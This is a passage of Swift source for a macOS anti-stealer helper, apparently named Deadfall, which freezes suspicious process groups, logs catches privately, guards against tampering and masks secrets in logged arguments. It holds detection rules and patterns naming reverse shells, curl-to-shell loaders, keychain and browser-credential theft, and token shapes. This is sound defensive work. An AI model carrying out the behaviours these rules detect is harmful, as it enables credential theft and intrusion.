var esPID: Int32 = 0

let finderPath = "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"
let appleProtected: Set<String> = ["Finder", "Dock", "WindowServer", "loginwindow", "SystemUIServer", "launchd", "kernel_task", "Terminal"]
let terminals: Set<String> = ["iTerm2", "Ghostty", "ghostty", "Warp", "stable"]

/// What Deadfall never freezes: macOS's desktop and Terminal, third-party terminals, this helper and its eslogger, and
/// Deadfall's own app. Apple's names count only for Apple's own binaries on the sealed system and a terminal needs a real
/// developer signature, so a /tmp/Terminal, a copy of kill saved as Dock, or a program named eslogger is frozen like anything else.
func isProtected(_ p: Proc) -> Bool {
    if p.exe == selfExe || p.exe == "/usr/bin/eslogger" || isOwnApp(p.exe) { return true }
    if appleProtected.contains(p.name) { return p.platform && sealed(p.exe) }
    if terminals.contains(p.name) { return !p.teamID.isEmpty && signer(p.exe) == p.teamID }
    return false
}

/// Deadfall's app in Applications, with every folder down to it root's: freezing it silences your alerts, and a catch of
/// something it started (the fire drill, a program in the cage) would otherwise climb to it as the parent. Signed ad hoc,
/// it looks like any program with no developer, which is what the climb stops. A copy anywhere else is anybody's.
func isOwnApp(_ exe: String, app: String = cfg.app,
              locked: (String) -> Bool = { var st = stat(); return lstat($0, &st) == 0 && st.st_uid == 0 && st.st_mode & 0o022 == 0 && !hasACL($0) }) -> Bool {
    app.hasPrefix("/Applications/") && exe == app + "/Contents/MacOS/Deadfall"
        && [app, app + "/Contents", app + "/Contents/MacOS", exe].allSatisfy(locked)
}

func pids(named name: String) -> [Int32] {
    var list = [Int32](repeating: 0, count: 8192)
    let n = proc_listallpids(&list, Int32(list.count * MemoryLayout<Int32>.size))
    return list.prefix(Int(max(n, 0))).filter { $0 > 0 && (execPath($0) as NSString).lastPathComponent == name }
}

/// Frozen process groups, with their leader's program, so a group number reused later isn't mistaken for one.
var frozenGroups: [Int32: String] = [:]
/// When each of those groups was frozen, in microseconds: only a program started before then can have made a late event.
var frozenAt: [Int32: Int64] = [:]
/// Catches frozen on their own, as their group holds something Deadfall must not stop, with when they started.
var frozenProcs: [Int32: Int64] = [:]

/// After a restart (applying settings, or a crash): catches an earlier run froze that are still paused, so letting them
/// go behind your back is still caught. While the program caught is still there and paused, under the same group, or,
/// for a group, while members that started before the catch are: the program caught may have deleted itself or ended.
func restoreFrozenGroups(from log: String = incidentsPath, live: () -> [Kin] = liveProcesses) {
    guard let text = try? String(contentsOfFile: log, encoding: .utf8) else { return }
    // Read once: once per catch whose program is gone kept protection off for 20 seconds at every start after 10,000 catches.
    lazy var running = live()
    for line in text.split(separator: "\n") where line.contains("\"frozen\"") {
        guard let d = (try? JSONSerialization.jsonObject(with: Data(line.utf8))) as? [String: Any],
              d["action"] as? String == "frozen", let scope = d["scope"] as? String, scope == "group" || scope == "process",
              let pid = (d["pid"] as? Int).map(Int32.init(truncatingIfNeeded:)), let g = (d["pgid"] as? Int).map(Int32.init(truncatingIfNeeded:)),
              g > 1 else { continue }
        let caught = (scope == "process" || getpgid(pid) == g) && stillFrozen(pid) && execPath(pid) == d["exe"] as? String
        let at = (d["time"] as? String).flatMap(iso.date(from:)).map { Int64($0.timeIntervalSince1970 * 1e6) } ?? 0
        guard caught || (scope == "group" && running.contains { $0.group == g && $0.start < at && stillFrozen($0.pid) }) else { continue }
        if scope == "group" { frozenGroups[g] = execPath(g); frozenAt[g] = at } else if let start = kinAt(pid)?.start { frozenProcs[pid] = start }
        restoreFamily(d, g)
    }
}

/// The account a process really runs as, whatever it became since: a sudo of yours is still yours.
func realUser(_ pid: Int32) -> uid_t? {
    var info = proc_bsdinfo()
    let size = Int32(MemoryLayout<proc_bsdinfo>.size)
    return proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, size) == size ? info.pbi_ruid : nil
}

/// Whether freezing a caught program's whole process group stops only what's its own. A program can move itself into any
/// group in its session, and an app's session is launchd's, where Finder, Deadfall's own app and programs of macOS's
/// service accounts lead groups too: one that joined such a group and then got caught would have this helper freeze them
/// for it. So every member must run as the same account, and be neither Deadfall's app nor something never stopped.
func ownGroup(_ members: [Kin], uid: uid_t, app: String, user: (Int32) -> uid_t? = realUser) -> Bool {
    members.allSatisfy { m in user(m.pid) == uid && m.exe != app && !spared(m) }
}

/// Freezes the offender. Returns (froze, id, scope) where scope is "group" or "process".
/// `orGroup`: if it already exited, as /bin/kill does right after sending its signal, freeze the group it ran in.
/// `account`: whose that group must be then, as the program can't be asked: the Mac's user (the self-test's own, in it).
/// `again`: a repeat of a catch of the same group.
func freeze(_ p: Proc, orGroup: Bool = false, again: Bool = false, account: uid_t = cfg.uid, scripts: () -> [Int32] = { pids(named: "osascript") }) -> (Bool, Int32, String) {
    if p.exe == finderPath && p.platform {
        // AppleScript drives Finder to grab files; freeze the scripts, not the desktop. Each one as any catch is: an app
        // that ran osascript with system() shares its group with it, and only the script is stopped then.
        var any = false
        // One already stopped did nothing new: its group keeps the time of its first freeze.
        for s in scripts() where freeze(Proc(pid: s, exe: execPath(s), platform: true), again: again || stillFrozen(s)).0 { any = true }
        return (any, 0, "scripts")
    }
    guard p.pid > 1, !isProtected(p) else { return (false, p.pid, "process") }
    // The pid must still be the program the event named, or it exited and the number was reused.
    // By start time when the event has one: a program that deleted its own file has no path left to compare.
    let alive = p.start.map { s in kinAt(p.pid)?.start == s } ?? ((execPath(p.pid) as NSString).lastPathComponent == p.name)
    guard alive || (orGroup && p.group > 1) else { return (false, p.pid, "process") }
    let group = alive ? getpgid(p.pid) : p.group
    guard group > 1, group != getpgrp() else { return (false, p.pid, "process") }
    // Gone, and its group's number now leads a program that started after it: the number was given out again. Not just a
    // group whose first program is gone too: macOS never hands out a number a live group still has.
    if !alive, let s = p.start, let lead = kinAt(group), lead.start > s { return (false, p.pid, "process") }
    let members = liveProcesses().filter { $0.group == group }.map { k -> Kin in var k = k; k.exe = execPath(k.pid); return k }
    let uid = (alive ? realUser(p.pid) : nil) ?? account
    // Shares a group with something we must not stop, or that isn't its to have stopped: just it, then its family.
    if isProtected(procAt(group)) || !ownGroup(members, uid: uid, app: cfg.app + "/Contents/MacOS/Deadfall") {
        guard alive, kill(p.pid, SIGSTOP) == 0 else { return (false, p.pid, "process") }
        frozenProcs = frozenProcs.filter { kinAt($0.key)?.start == $0.value }                  // the ones gone
        if let start = kinAt(p.pid)?.start { frozenProcs[p.pid] = start }
        return (true, p.pid, "process")
    }
    frozenGroups[group] = execPath(group)
    // A repeat stops its group again but is the same catch: it keeps the time of that catch's freeze.
    if !again || frozenAt[group] == nil { frozenAt[group] = Int64(Date().timeIntervalSince1970 * 1e6) }
    return (killpg(group, SIGSTOP) == 0, group, "group")
}

let iso = ISO8601DateFormatter()

/// Catches whose program is usually a tool someone else is driving.
let climbRules: Set<String> = ["decoy", "guarded-file", "browser-credentials", "notes-grab", "fake-password-prompt", "password-check",
                               "browser-key", "finder-file-grab", "archive-upload", "ransomware", "loader", "tamper"]

/// What started a caught tool, when it's a script or a program with no developer of the same account, outside the group
/// that was just frozen: a stealer that moves each helper into a group of its own (setsid) would otherwise go on and
/// start the next one. Up to three steps, and never past a terminal (you), an app with a developer's signature (not a signed interpreter), one of
/// macOS's own programs that isn't a shell or tool, launchd, or anything Deadfall never freezes.
func freezeAbove(_ p: Proc, group: Int32, uid: uid_t) -> [Kin] {
    // Above the fire drill is only Deadfall's app, which started it.
    if isDrill(p) { return [] }
    var out: [Kin] = [], pid = p.ppid
    for _ in 0..<3 {
        guard pid > 1, let k = kinAt(pid), k.uid == uid, k.group != group, !hasTTY(pid) else { break }
        let a = procAt(pid)
        guard climbs(a), !isProtected(a), a.exe != selfExe, kill(pid, SIGSTOP) == 0 else { break }
        var frozen = k
        frozen.exe = a.exe
        out.append(frozen)
        pid = k.ppid
    }
    return out
}
/// The fire drill in Deadfall's locked app.
func isDrill(_ p: Proc, app: String = cfg.app,
             locked: (String) -> Bool = { var st = stat(); return lstat($0, &st) == 0 && st.st_uid == 0 && st.st_mode & 0o022 == 0 && !hasACL($0) }) -> Bool {
    p.signingID == "local.deadfall.drill" && app.hasPrefix("/Applications/") && p.exe == app + "/Contents/Resources/deadfall-drill"
        && [app, app + "/Contents", app + "/Contents/Resources", p.exe].allSatisfy(locked)
}
/// A shell or one of Apple's tools a script drives, or a program with no developer's signature: what a stealer runs as.
/// Or a signed interpreter, python.org's Python or Node: its signature says nothing about the script it runs.
func climbs(_ a: Proc) -> Bool {
    a.platform ? sealed(a.exe) && (Engine.shells.contains(a.tool) || Engine.stealerTools.contains(a.tool)) : a.teamID.isEmpty || Engine.interpreter(a)
}
/// Whether a process has a terminal: then it's in your session at a prompt, not a script launchd started.
func hasTTY(_ pid: Int32) -> Bool {
    var info = proc_bsdinfo()
    let size = Int32(MemoryLayout<proc_bsdinfo>.size)
    return proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, size) == size && info.e_tdev != UInt32.max && info.e_tdev != 0
}

/// Appends as root without following a symlink planted in place of the log. False when it couldn't.
@discardableResult
func append(_ path: String, _ data: Data) -> Bool {
    let fd = Darwin.open(path, O_WRONLY | O_APPEND | O_CREAT | O_NOFOLLOW | O_CLOEXEC, 0o600)
    guard fd >= 0 else { return false }
    defer { close(fd) }
    privatize(fd, uid: cfg.uid)
    return data.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) } == data.count
}

/// What's in a file only you should read (what ran in your account, your guards and trusted apps): root's, closed to
/// every other account, with read access for you alone. Every account on the Mac could read the catch log before.
func privatize(_ fd: Int32, uid: uid_t) {
    var st = stat()
    guard uid != 0, fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG, st.st_uid == geteuid() else { return }
    let current = acl_get_fd_np(fd, ACL_TYPE_EXTENDED)
    if let current { acl_free(UnsafeMutableRawPointer(current)) }
    guard st.st_mode & 0o077 != 0 || current == nil else { return }
    _ = fchmod(fd, 0o600)
    var id = uuid_t(0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
    var acl: acl_t? = acl_init(1)
    guard withUnsafeMutableBytes(of: &id, { mbrUIDToUUID(uid, $0.baseAddress!.assumingMemoryBound(to: UInt8.self)) }) == 0, let made = acl else { return }
    defer { acl_free(UnsafeMutableRawPointer(made)) }
    var entry: acl_entry_t?, perms: acl_permset_t?
    guard acl_create_entry(&acl, &entry) == 0, let entry, acl_set_tag_type(entry, ACL_EXTENDED_ALLOW) == 0,
          withUnsafePointer(to: &id, { acl_set_qualifier(entry, $0) }) == 0,
          acl_get_permset(entry, &perms) == 0, let perms, acl_add_perm(perms, ACL_READ_DATA) == 0, acl_set_permset(entry, perms) == 0 else { return }
    _ = acl_set_fd_np(fd, acl!, ACL_TYPE_EXTENDED)
}
@_silgen_name("mbr_uid_to_uuid") func mbrUIDToUUID(_ uid: uid_t, _ uu: UnsafeMutablePointer<UInt8>) -> Int32
func privatize(_ path: String, uid: uid_t) {
    let fd = Darwin.open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
    guard fd >= 0 else { return }
    privatize(fd, uid: uid)
    close(fd)
}

/// Why Deadfall can't do its job right now, for the app to show: the catch log can't be written, or events were dropped.
let problemLock = NSLock()
var recordProblem = "", streamProblem = "", preventionProblem = ""
func problems() -> String? {
    problemLock.lock(); defer { problemLock.unlock() }
    let p = [recordProblem, streamProblem, preventionProblem].filter { !$0.isEmpty }.joined(separator: " ")
    return p.isEmpty ? nil : p
}

/// Root writes here, so it must be a real directory only root can write to.
func supportDirIsSafe() -> Bool {
    var st = stat()
    return lstat(supportDir, &st) == 0 && st.st_mode & S_IFMT == S_IFDIR && st.st_uid == 0 && st.st_mode & 0o022 == 0
}

func writeStatus(_ state: String, _ message: String = "") {
    let d: [String: Any] = ["state": state, "message": message, "pid": getpid(), "time": iso.string(from: Date())]
    guard let data = try? JSONSerialization.data(withJSONObject: d) else { return }
    FileManager.default.createFile(atPath: statusPath, contents: data, attributes: [.posixPermissions: 0o644])
}

func consoleUID(_ fallback: uid_t) -> uid_t {
    var st = stat()
    return stat("/dev/console", &st) == 0 && st.st_uid != 0 ? st.st_uid : fallback
}

/// An access list can let you write to a root-owned file whatever its mode says.
func hasACL(_ path: String) -> Bool {
    guard let acl = acl_get_link_np(path, ACL_TYPE_EXTENDED) else { return false }
    acl_free(UnsafeMutableRawPointer(acl))
    return true
}

/// Whether code running as you could change Deadfall's app: it must be root's, closed to writes, and signed like this helper.
/// nil when it's safe. Otherwise Apply could hand your password to a replaced app.
func appProblem(_ cfg: Config) -> String? {
    guard !cfg.app.isEmpty else { return nil }
    guard cfg.app.hasPrefix("/Applications/") else {
        return "Deadfall runs from a folder other programs can change. Move it to Applications, then turn protection off and on."
    }
    for path in [cfg.app, cfg.app + "/Contents", cfg.app + "/Contents/MacOS", cfg.app + "/Contents/MacOS/Deadfall"] {
        var st = stat()
        guard lstat(path, &st) == 0, st.st_uid == 0, st.st_mode & 0o022 == 0, !hasACL(path) else {
            return "Deadfall's app can be changed by other programs. Turn protection off and on to fix it."
        }
    }
    return signer(cfg.app) == signer(selfExe) ? nil : "Deadfall's app isn't signed by the same developer as its helper. Reinstall Deadfall."
}

var warnedReplaced = false

/// Brings Deadfall forward, by its path, and only once it checks out: LaunchServices could pick a look-alike by bundle ID.
/// `activate`: bring it to the front, for an attack on Deadfall itself. Otherwise it's started in the background if it isn't
/// running, and left where it is if it is: it shows the catch itself, and coming forward took the screen from what you were doing.
func surfaceApp(_ cfg: Config, activate: Bool = true) {
    let uid = consoleUID(cfg.uid), exe = cfg.app + "/Contents/MacOS/Deadfall"
    // Even `open -g` sends a running app a reopen, which brings back a window you closed. Only yours, from the app root
    // keeps, and not paused, counts: another account's, a look-alike or a frozen one doesn't show you the catch.
    // Limit: a copy started suspended (posix_spawn's START_SUSPENDED) looks running; killing the app is a tamper catch,
    // which always opens it.
    if !activate, isOwnApp(exe), pids(named: "Deadfall").contains(where: { execPath($0) == exe && kinAt($0)?.uid == uid && !stillFrozen($0) }) { return }
    var args = ["asuser", String(uid), "/usr/bin/open"] + (activate ? [] : ["-g"])
    if cfg.app.isEmpty {
        args += ["-b", cfg.bundle]                              // installed before the helper knew the app's path
    } else if !cfg.app.hasPrefix("/Applications/") || appProblem(cfg) == nil {
        // Limit: a copy outside Applications is yours to change anyway, so it's opened unchecked, as before.
        args += ["-a", cfg.app]
    } else {
        if !warnedReplaced { recordAlert("Deadfall's app was replaced", "Don't type your password into it. Reinstall Deadfall from a copy you trust.", exe: cfg.app) }
        warnedReplaced = true
        return
    }
    let p = Process()
    p.executableURL = URL(fileURLWithPath: "/bin/launchctl")
    p.arguments = args
    try? p.run()
}

/// What a freezing rule does right now: the user's choice, or alert only while learning mode lasts.
func responseMode(_ cfg: Config, _ now: Date = Date()) -> String {
    now.timeIntervalSince1970 < cfg.alertUntil ? "alert" : cfg.response
}

/// Ends what freeze() stopped, and its family. SIGKILL works on stopped processes.
func end(_ scope: String, _ id: Int32) {
    switch scope {
    case "group": killpg(id, SIGKILL)
    case "scripts":                                     // only the scripts freeze() stopped: a group it froze, or the script alone
        for s in pids(named: "osascript") { let g = getpgid(s); if frozenGroups[g] != nil { killpg(g, SIGKILL) } else if frozenProcs[s] != nil { kill(s, SIGKILL) } }
    default: kill(id, SIGKILL)
    }
    settle(id, SIGKILL)
}

/// An event a program made just before its group was frozen, read after: it's stopped already, or it's gone and its group
/// is still held, as each cat of a stealer's burst of copies is. One that joined a frozen group afterwards (setpgid) is
/// still running, so it's caught in full. Only programs started before the freeze count, and only that freeze's: a group
/// number ended and given out again, or a program that stopped itself in it later, is a new catch. `at`, when the event
/// says, is when it was made: one made after the freeze (the group let go a moment, by fg or a stranger, then stopped
/// again) is new too. 50 ms covers a call already under way when the stop landed.
func repeatCatch(_ pid: Int32, group: Int32 = 0, start: Int64? = nil, at: Int64? = nil) -> Bool {
    if stillFrozen(pid) {
        let g = getpgid(pid)
        guard frozenGroups[g] != nil, let froze = frozenAt[g], let began = kinAt(pid)?.start, began < froze else { return false }
        return at.map { $0 < froze + 50_000 } ?? true
    }
    guard group > 1, let start, kinAt(pid)?.start != start, frozenGroups[group] != nil, let froze = frozenAt[group], start < froze,
          at.map({ $0 < froze + 50_000 }) ?? true else { return false }
    return liveProcesses().contains { $0.group == group && $0.start < froze && stillFrozen($0.pid) }
}

/// Whether a catch is still frozen. A group's by anything left in it: the program it's numbered after may have exited
/// before the freeze, as curl does in `curl … | bash`.
func stillHeld(_ scope: String, _ id: Int32) -> Bool {
    scope == "group" ? liveProcesses().contains { $0.group == id && stillFrozen($0.pid) } : stillFrozen(id)
}

func stillFrozen(_ pid: Int32) -> Bool {
    var info = proc_bsdinfo()
    let size = Int32(MemoryLayout<proc_bsdinfo>.size)
    return proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, size) == size && info.pbi_status == UInt32(SSTOP)
}

func record(_ fields: [String: Any]) {
    guard var data = try? JSONSerialization.data(withJSONObject: fields) else { return }
    data.append(0x0A)
    let ok = supportDirIsSafe() && append(incidentsPath, data)
    // A catch that can't be written never reaches the app: say so where it looks, and in the helper's own log.
    let why = ok ? "" : "Deadfall can't write its list of catches (\(String(cString: strerror(errno)))), so the app won't show new ones. Restart protection, or check the disk isn't full."
    if !ok { FileHandle.standardError.write(Data("deadfalld: \(why) Lost: \(fields["title"] as? String ?? "")\n".utf8)) }
    problemLock.lock(); let changed = recordProblem != why; recordProblem = why; problemLock.unlock()
    if changed { writeStatus("running", problems() ?? "") }
}

/// A critical alert about Deadfall itself, not tied to a process. Also written to /Library/Logs/deadfalld.log.
func recordAlert(_ title: String, _ detail: String, exe: String = "") {
    FileHandle.standardError.write(Data("deadfalld: \(title). \(detail)\n".utf8))
    record(["id": UUID().uuidString, "time": iso.string(from: Date()), "severity": Severity.critical.rawValue, "rule": "tamper",
            "title": title, "detail": detail, "pid": 0, "pgid": 0, "scope": "process", "exe": exe, "team": "",
            "platform": sealed(exe), "target": exe, "action": "alert"])
}

func respond(_ cfg: Config, _ p: Proc, _ v: Verdict, at: Int64? = nil) {
    var froze = false, id = p.pid, scope = "process"
    let repeatHit = repeatCatch(p.pid, group: p.group, start: p.start, at: at)
    if v.refreeze > 1 { killpg(v.refreeze, SIGSTOP) }
    if v.restop > 1 { kill(v.restop, SIGSTOP) }
    if v.rule == "tamper" {
        if v.target == selfExe { refusedStop = Date() }
        FileHandle.standardError.write(Data("deadfalld: \(v.title). \(v.detail)\n".utf8))     // /Library/Logs/deadfalld.log, in case the catch log goes
    }
    if v.resume > 1 { kill(v.resume, SIGCONT) }
    let mode = responseMode(cfg)
    // A tool someone drives (cat copying your keychain, dscl testing a password) is often gone before the freeze: its group.
    if v.freeze && mode != "alert" { (froze, id, scope) = freeze(p, orGroup: climbRules.contains(v.rule), again: repeatHit) }
    // What it set loose, and on a theft what it was packing: before anything slower, while the window is shortest.
    var kin: [Kin] = [], held: [Held] = []
    // A repeat catch of a group already frozen (events it made just before the freeze, read after it) adds nothing: its
    // family is frozen and its files locked by the first. Doing it all again per event is what lagged the Mac in a burst.
    // Limit: so a theft caught only after a lesser catch of the same group locks nothing. Track locking per group if that matters.
    if froze && scope != "scripts" && !repeatHit {
        let roots = scope == "group" ? liveProcesses().filter { $0.group == id } : [kinAt(id)].compactMap { $0 }
        kin = freezeFamily(roots)
        if scope == "group", climbRules.contains(v.rule) { kin += freezeAbove(p, group: id, uid: realUser(p.pid) ?? cfg.uid) }
        if lockRules.contains(v.rule) {
            held = lockStaged(roots + kin) { path in
                cfg.decoys.contains(path) || cfg.guards.contains { path == $0.root || ($0.root.hasSuffix("/") && path.hasPrefix($0.root)) }
            }
        }
        remember(id, roots: roots, kin: kin, held: held)
    }
    // How it got started, read after the freeze (so it never delays one) and before an end, while it's all still there.
    // Two seconds at most: a file in the chain can sit on a network disk that stopped answering.
    var story: (chain: [[String: Any]], responsible: [String: Any]?) = ([], nil)
    if let s = bounded(2, { storyline(p) }) { story = s } else {
        FileHandle.standardError.write(Data("deadfalld: reading what led to \(p.name) took too long, so the catch is recorded without it.\n".utf8))
    }
    if froze && mode == "end" { end(scope, id) }
    let incident = UUID().uuidString
    // A repeat is kept as evidence, but it's the same catch: one alert, one answer, one timer.
    let action = froze ? (mode == "end" ? "ended" : repeatHit ? "repeat" : "frozen") : (v.freeze && mode != "alert" ? "freeze-failed" : "alert")
    var fields: [String: Any] = [
        "id": incident, "time": iso.string(from: Date()), "severity": v.severity.rawValue,
        "rule": v.rule, "title": v.title, "detail": v.detail, "pid": p.pid, "pgid": id, "scope": scope,
        "exe": p.exe, "team": p.teamID, "platform": p.platform, "target": v.target, "action": action,
        "did": Engine.did[v.rule] ?? v.title, "chain": story.chain,
    ]
    if let affected = v.affected { fields["affected"] = affected }
    if let r = story.responsible { fields["responsible"] = r }
    if !kin.isEmpty { fields["family"] = kin.map(\.record) }
    if !held.isEmpty { fields["held"] = held.map(\.record) }
    // What Let it continue approves, and what trusting a program with no developer pins it to: the code that was caught.
    if !p.cdhash.isEmpty { fields["cdhash"] = p.cdhash }
    record(fields)
    if action == "frozen" && cfg.endAfter > 0 {
        let caughtAt = Int64(Date().timeIntervalSince1970 * 1e6)
        // Nobody answered in time: end it, and say so with a line the app reads as this incident's outcome.
        DispatchQueue.global().asyncAfter(deadline: .now() + cfg.endAfter) {
            // Running again while its family and files are still held: nobody decided (that settles them), so something
            // let it go behind your back, and it ends like one nobody answered. Only a program from before the catch,
            // never a later one given the same number.
            let resumed = scope != "scripts" && !stillHeld(scope, id) && undecided(id)
                && liveProcesses().contains { (scope == "group" ? $0.group : $0.pid) == id && $0.start < caughtAt }
            // Let go, if it runs again and you decided; otherwise gone. Its family follows either way.
            guard scope == "scripts" || stillHeld(scope, id) || resumed else {
                settle(id, (scope == "group" ? killpg(id, 0) : kill(id, 0)) == 0 ? SIGCONT : SIGKILL); return
            }
            end(scope, id)
            for k in ["did", "chain", "responsible", "family", "held"] { fields[k] = nil }      // the story belongs to the catch, not its ending
            fields["id"] = UUID().uuidString
            fields["time"] = iso.string(from: Date())
            fields["rule"] = "auto-end"
            fields["severity"] = Severity.low.rawValue
            fields["target"] = incident
            fields["action"] = "ended"
            record(fields)
        }
    }
    if (v.severity == .critical || v.severity == .high) && !repeatHit {
        // After a tamper, give a killed app a second to be gone, or open would only find the dying one.
        if v.rule == "tamper" { DispatchQueue.global().asyncAfter(deadline: .now() + 1) { surfaceApp(cfg) } } else { surfaceApp(cfg, activate: false) }
    }
}

// MARK: - Storyline: the programs that led to a catch

extension Engine {
    /// What each rule caught a program doing, in plain words, recorded with every catch. Every rule has them: the
    /// self-test fails on a rule it raises that isn't here, and the app's self-test checks each has an outcome and a checklist.
    static let did: [String: String] = [
        "decoy": "opened a decoy that only something hunting for passwords would look for",
        "guarded-file": "read a file you guarded without being the app it belongs to",
        "browser-credentials": "read a browser's saved passwords or cookies without being that browser",
        "notes-grab": "read your notes without being Notes or an app you installed",
        "fake-password-prompt": "showed a fake password prompt to capture your login password",
        "password-check": "tested a password against your Mac account",
        "browser-key": "asked the keychain for the key that unlocks your browser's saved passwords",
        "finder-file-grab": "told Finder to copy your files",
        "archive-upload": "started uploading a packed archive from a temporary folder",
        "ransomware": "rewrote many of your files with scrambled data within seconds",
        "crypto-miner": "started mining cryptocurrency",
        "hidden-home-binary": "ran a hidden program or script from your home folder or a shared one",
        "pipe-to-shell": "downloaded a script and ran it straight away",
        "unsigned-temp": "ran an unsigned program or a script from a folder any program can write to",
        "terminal-killed": "closed Terminal from a script",
        "gatekeeper-off": "tried to turn off Gatekeeper",
        "gatekeeper-override": "was opened after macOS warned it couldn't be checked",
        "persistence": "set something to start every time you log in",
        "xprotect": "was flagged by Apple's own malware scanner",
        "new-user": "created a new user account",
        "screen-sharing": "let someone view or control this screen from another device",
        "tamper": "tried to stop, pause or change Deadfall",
        "first-run": "was about to run for the first time, downloaded and not known to be checked by Apple",
        "disk-image-script": "ran a script straight from a downloaded disk image",
        "loader": "downloaded a script or program and ran it straight away",
        "backup-wipe": "tried to delete or switch off your Time Machine backups",
        "permission": "was given a powerful permission, such as Full Disk Access or Screen Recording, or wiped the ones you chose",
        "startup-changed": "changed a place your Mac runs things from: at login, in every new Terminal window, or in Git or an AI tool",
        "backdoor-access": "opened a way into this Mac: a login key, a sudo rule or a password module",
        "traffic-hijack": "changed where this Mac's web traffic goes, or which certificates it trusts",
        "script-editor": "downloaded something from a script run in Script Editor",
        "reverse-shell": "connected a shell to another computer, for someone there to type commands on this Mac",
        "wallet-changed": "changed the files of a crypto wallet app",
    ]
}

/// A process's arguments as macOS keeps them (KERN_PROCARGS2): argc, the program's path, padding, the arguments, then
/// the environment, which is never read.
func procArgs(_ buf: [UInt8]) -> [String] {
    guard buf.count > 4 else { return [] }
    let argc = Int(buf.withUnsafeBytes { $0.loadUnaligned(as: Int32.self) })
    var i = 4, out: [String] = []
    while i < buf.count && buf[i] != 0 { i += 1 }        // the program's path
    while i < buf.count && buf[i] == 0 { i += 1 }        // padding
    while out.count < argc && i < buf.count {
        let start = i
        while i < buf.count && buf[i] != 0 { i += 1 }
        out.append(String(decoding: buf[start..<i], as: UTF8.self))
        i += 1
    }
    return out
}

func procArgs(_ pid: Int32) -> [String] {
    var mib: [Int32] = [CTL_KERN, KERN_PROCARGS2, pid], size = 0
    guard sysctl(&mib, 3, nil, &size, nil, 0) == 0, size > 4 else { return [] }
    var buf = [UInt8](repeating: 0, count: size)
    guard sysctl(&mib, 3, &buf, &size, nil, 0) == 0 else { return [] }
    return procArgs(Array(buf.prefix(size)))
}

/// The patterns `masked` uses, compiled once: the event loop masks arguments for every catch.
enum Mask {
    static let name = #"[\w.-]*(?:pass(?:word|wd|phrase)?|pwd|secret|token|api[-_]?key|access[-_]?key|private[-_]?key|auth\w*|credential|cookie|session|signature)[\w.-]*"#
    static func re(_ p: String, anyCase: Bool = true) -> NSRegularExpression { try! NSRegularExpression(pattern: p, options: anyCase ? [.caseInsensitive] : []) }
    static let flag = re("^--?" + name + "$")                                                     // --password hunter2
    // --token=x, ?sig=x, KEY='a b'. Not token=$(curl …|sh): that's a command, and hiding it would hide what ran.
    static let assigned = re("(" + name + #"=)(?:'[^']*'|"[^"]*"|[^&\s;|()$'"`]+)"#)
    /// A value as a shell writes it: quoted, or up to the next space or shell symbol.
    static let value = #"(?:'[^']*'|"[^"]*"|[^\s;|&]+)"#
    /// Tools whose -p, -P, -k or -K is a password: security unlock-keychain -p, sshpass -p, zip -P, openssl -k.
    static let tools: Set<String> = ["security", "sshpass", "zip", "unzip", "openssl"]
    /// The same inside a command string, as sh -c or osascript's do shell script gets it: a secret-named flag's value,
    /// those tools' passwords, the password dscl authonly tests, and AppleScript's password "…".
    static let inline = re("(" + [#"\s--?"# + name + #"\s+"#, #"\b(?:"# + tools.sorted().joined(separator: "|") + #")\b[^;|&\n]*?\s-[pk]\s+"#,
                                  #"\bauthonly\s+"# + value + #"\s+"#, #"\bdscl\b[^;|&\n]*?\s-P\s+"#, #"\bpassword\s+(?=\\?")"#].joined(separator: "|") + ")" + value)
    /// echo '<password>' | sudo -S: what's echoed into sudo -S is the password.
    static let piped = re(#"(\b(?:echo|printf)\s)(?:'[^']*'|"[^"]*"|[^;|&\n'"])*(\|\s*sudo\s(?:\s*-\w+)*?\s*-\w*S)"#, anyCase: false)
    static let userinfo = re(#"(://[^/:@\s]+:)[^@/\s]+@"#)                                       // https://me:pw@host
    static let userpass = re(#"^([^:]*:).+$"#)                                                    // curl -u me:pw
    static let header = re(#"^((?:authorization|cookie|x-api-key|[\w-]*token)\s*:\s*(?:bearer\s+|basic\s+)?).+$"#)
    static let shapes = re([#"AKIA[0-9A-Z]{16}"#, #"ASIA[0-9A-Z]{16}"#, #"gh[pousr]_[A-Za-z0-9]{20,}"#, #"github_pat_\w{20,}"#, #"xox[abprs]-[\w-]{10,}"#,
                            #"sk-[\w-]{20,}"#, #"eyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{8,}"#, #"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*"#].joined(separator: "|"), anyCase: false)
    static let opaque = re(#"^[A-Za-z0-9+/=_-]{40,}$"#)

    static func sub(_ r: NSRegularExpression, _ s: String, _ with: String) -> String {
        r.stringByReplacingMatches(in: s, range: NSRange(s.startIndex..., in: s), withTemplate: with)
    }
    static func hits(_ r: NSRegularExpression, _ s: String) -> Bool { r.firstMatch(in: s, range: NSRange(s.startIndex..., in: s)) != nil }
}

/// Arguments fit for the catch log: anything that looks like a secret becomes •••, and long ones are cut short.
/// Limit: shape-based, so a secret in a shape it doesn't know (a bare password as an argument) is kept. So arguments
/// stay out of what goes to Telegram and Obsidian.
func masked(_ raw: [String]) -> [String] {
    // Only the first 160 are kept; masking 40 more first means a secret cut in half there is still caught. Counted in
    // Unicode scalars before any pattern runs: one letter with thousands of accents on it is a single Character, and
    // the patterns would crawl through every accent.
    let args = raw.map { String(String.UnicodeScalarView($0.unicodeScalars.prefix(200))) }
    let authonly = args.firstIndex { $0.lowercased().hasSuffix("authonly") }       // dscl . authonly <user> <password>
    let tool = args.first.map { ($0 as NSString).lastPathComponent } ?? ""
    let addsPassword = tool == "security" && args.contains { $0.hasPrefix("add-") }
    var out: [String] = [], total = 0
    for (k, arg) in args.enumerated() {
        let prev = k > 0 ? args[k - 1] : ""
        var s = arg
        if (prev.hasPrefix("-") && prev.count < 64 && Mask.hits(Mask.flag, prev)) || (authonly.map { k > $0 + 1 } ?? false) || (addsPassword && prev == "-w")
            || (Mask.tools.contains(tool) && ["-p", "-P", "-k", "-K"].contains(prev)) || (tool == "dscl" && prev == "-P") {
            s = "•••"
        } else {
            // Each pattern only where it could match: most arguments are short and plain.
